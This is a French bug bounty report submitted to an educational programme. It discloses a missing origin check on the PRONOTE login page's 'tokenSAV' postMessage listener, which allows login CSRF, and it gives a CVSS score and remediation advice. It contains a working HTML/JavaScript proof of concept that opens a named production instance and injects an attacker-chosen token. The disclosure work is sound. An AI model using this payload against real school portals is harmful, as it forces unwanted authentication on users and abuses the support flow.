# Rapport Yogosha — Authentification forcée via `postMessage` sans contrôle d'origine

**Auteur :** cpkakaping-arch
**Programme :** Bug Bounty Pédagogique — Hack Ton Lycée 2026
**Date de la découverte :** 27 octobre 2026
**Instances concernées :** `0000112p` et `0000114p`

---

## Champs à saisir dans le formulaire Yogosha

**Titre**

> Absence de validation d'origine sur l'écouteur `postMessage` « tokenSAV » de la page de connexion — authentification forcée (login CSRF)

**Vulnérabilité**

`OWASP Web → Cross Site Request Forgery (CSRF)`

Une origine non vérifiée déclenche une authentification que l'utilisateur n'a pas demandée : c'est
la définition d'une action forcée. Deux entrées alternatives sont défendables si le client préfère
classer autrement : `OWASP Web → Insecure Design`, ou côté API
`OWASP API → Unrestricted Access to Sensitive Business Flows` (le flux d'assistance `tokenSAV`
devient déclenchable depuis n'importe quelle origine).

**URL du périmètre**

`https://0000112p.index-education.net/pronote/eleve.html?fd=1`

Le code est commun à tous les espaces ; le comportement a été confirmé sur le bundle de l'espace
élèves en version 2026.2.7.

**Score CVSS (v4.0)**

`2.1` — vecteur `CVSS:4.0/AV:N/AC:L/AT:P/PR:N/UI:A/VC:N/VI:L/VA:N/SC:N/SI:N/SA:N`
— sévérité **Faible**

Métriques à cocher dans l'éditeur CVSS du formulaire :

| Métrique | Valeur | Justification |
|---|---|---|
| Vecteur d'attaque (AV) | **Réseau (N)** | Le PoC est servi depuis n'importe quel site web. |
| Complexité de l'attaque (AC) | **Faible (L)** | Un `window.open` et un `postMessage`, aucune condition de course. |
| Conditions d'attaque (AT) | **Présent (P)** | L'obtention d'une session réellement utilisable suppose un jeton SAV valide, condition que nous n'avons pas pu vérifier. Retenue par prudence. |
| Privilèges requis (PR) | **Inexistant (N)** | Aucune authentification préalable n'est nécessaire pour déclencher le flux. |
| Interaction utilisateur (UI) | **Actif (A)** | La victime doit ouvertement visiter la page tierce, qui ouvre la fenêtre fille. |
| Confidentialité système vulnérable (VC) | **Inexistante (N)** | Aucune donnée n'est lue. |
| Intégrité du système vulnérable (VI) | **Faible (L)** | L'état d'authentification devient celui choisi par le tiers. |
| Disponibilité système vulnérable (VA) | **Inexistante (N)** | Le service reste disponible malgré les tentatives répétées. |
| Confidentialité sous-système (SC) | **Inexistante (N)** | Aucun autre composant atteint. |
| Intégrité sous-système (SI) | **Inexistante (N)** | Idem. |
| Disponibilité sous-système (SA) | **Inexistante (N)** | Idem. |

Note de transparence : c'est `AT:P` qui maintient le score à `2.1` (Faible). Si le client considère
qu'un attaquant disposant de son propre jeton relève de ses propres moyens et non d'une condition
subie, la métrique passe à `AT:N` et le score devient `5.1` (Moyenne). Nous avons volontairement
retenu la lecture conservatrice, l'impact complet n'ayant pas été démontré faute de jeton valide.

---

## Description

Depuis une page tierce, il est possible de forcer la page de connexion PRONOTE à déclencher une
authentification avec un jeton choisi par l'attaquant, sans que la page ne vérifie **ni l'origine**
du message reçu, **ni son émetteur**. Le service expose pourtant lui-même un flux destiné à
l'assistance (SAV) qui utilise ce jeton : l'écouteur mis en place pour ce flux accepte n'importe
quel message, y compris ceux qui ne proviennent pas de l'application.

### Mécanisme

Lorsque la page de connexion est ouverte dans une fenêtre fille (présence de `window.opener`), elle
installe un écouteur `message` et s'annonce auprès de sa fenêtre parente :

```js
if (window && window.opener) {
  window.addEventListener('message', this.messageTokenSAV.bind(this), false);
  window.opener.postMessage(JSON.stringify({ loaded: true }), '*');
}
```

Le traitement du message se contente de parser la donnée reçue et d'adopter le champ `tokenSAV`
s'il est présent :

```js
messageTokenSAV(aEvent) {
  if (aEvent && aEvent.data) {
    const lData = JSON.parse(aEvent.data);
    if (lData && lData.tokenSAV) {
      this.tokenSAV = lData.tokenSAV;
      this._authentificationTokenSAV();
    }
  }
}

_authentificationTokenSAV() {
  this.setTokenSAV(this.tokenSAV);
  this.identification();
}
```

Aucune occurrence de `aEvent.origin` ni de `aEvent.source` dans ce chemin de code. Le jeton fourni
devient le matériau de clé utilisé par `identification()` (via `getCle()`, qui donne la priorité à
`tokenSAV`), et une tentative de connexion est déclenchée immédiatement.

### Impact

- **Authentification forcée / login CSRF** : un site tiers peut placer le navigateur d'un
  utilisateur dans un état d'authentification choisi par l'attaquant. Combiné au détournement de
  clic décrit dans un autre rapport, cela permet de faire travailler une victime dans le compte de
  l'attaquant (messages, documents, informations personnelles écrits à son insu).
- **Détournement du flux d'assistance** : le jeton SAV est prévu pour un usage précis ; il devient
  injectable depuis n'importe quelle origine, ce qui contourne l'intention du mécanisme.
- **Sollicitation répétée du service** : rien n'empêche une page tierce d'envoyer des messages en
  boucle, chaque message déclenchant une tentative d'authentification côté serveur.

## Exemple concret

Page tierce minimale, hébergée sur un domaine quelconque (aucun besoin d'être authentifié) :

```html
<!DOCTYPE html>
<html><body>
<script>
  // 1. On ouvre la page de connexion dans une fenêtre fille (window.opener est alors défini).
  const w = window.open('https://0000112p.index-education.net/pronote/eleve.html?fd=1');

  // 2. Dès que la page s'annonce, on lui impose un jeton arbitraire.
  window.addEventListener('message', (e) => {
    let d; try { d = JSON.parse(e.data); } catch (_) { return; }
    if (d && d.loaded) {
      w.postMessage(JSON.stringify({ tokenSAV: 'JETON-CONTROLE-PAR-L-ATTAQUANT' }), '*');
    }
  });
</script>
</body></html>
```

Dans l'onglet ouvert, l'observateur réseau du navigateur montre alors, **sans aucune action de
l'utilisateur**, l'envoi immédiat des requêtes `appelfonction` `Identification` puis
`Authentification` à destination de `/pronote/`, portant la valeur du jeton imposée par la page
tierce.

## Limites du test (à lire avant évaluation)

Le constat a été établi par analyse du bundle JavaScript public de la version 2026.2.7, complétée
par le déclenchement du flux depuis une page tierce. Aucun jeton SAV valide n'a été utilisé, donc
l'obtention d'une session utilisable dépend de la validité du jeton : ce point n'est pas démontré.
Ce qui **est** démontré, c'est que la page exécute l'instruction d'authentification demandée par une
origine non vérifiée, ce qui est la faille elle-même. Aucune donnée n'a été lue et aucune requête
n'a été poursuivie au-delà de la tentative.

## Pistes de remédiation

- Vérifier systématiquement `aEvent.origin` contre l'origine attendue **et** `aEvent.source ===
  window.opener` avant tout traitement ; ignorer silencieusement les messages non conformes.
- Valider le format et la longueur de `tokenSAV` avant usage (longueur et alphabet attendus), et
  refuser toute valeur non conforme.
- Retirer l'écouteur dès la fin du flux (`removeEventListener`) et refuser tout message reçu après
  l'initialisation.
- Remplacer `window.opener.postMessage(..., '*')` par une origine explicite plutôt que `*`.
- Côté serveur, rendre le jeton SAV à usage unique, de courte durée de vie, et lié à une session
  navigateur, afin qu'un jeton injecté ne puisse pas établir d'authentification à lui seul.

## Conclusion

La page de connexion accepte des instructions d'authentification provenant de n'importe quelle
origine. Un site tiers peut donc imposer un jeton et déclencher une connexion sans le consentement
de l'utilisateur : c'est une prise de contrôle du flux d'authentification à des fins de login CSRF.
La correction est localisée à quelques lignes (contrôle d'origine et d'émetteur, validation du
jeton, retrait de l'écouteur) et n'a aucun impact fonctionnel sur le flux d'assistance s'il est
correctement encadré.
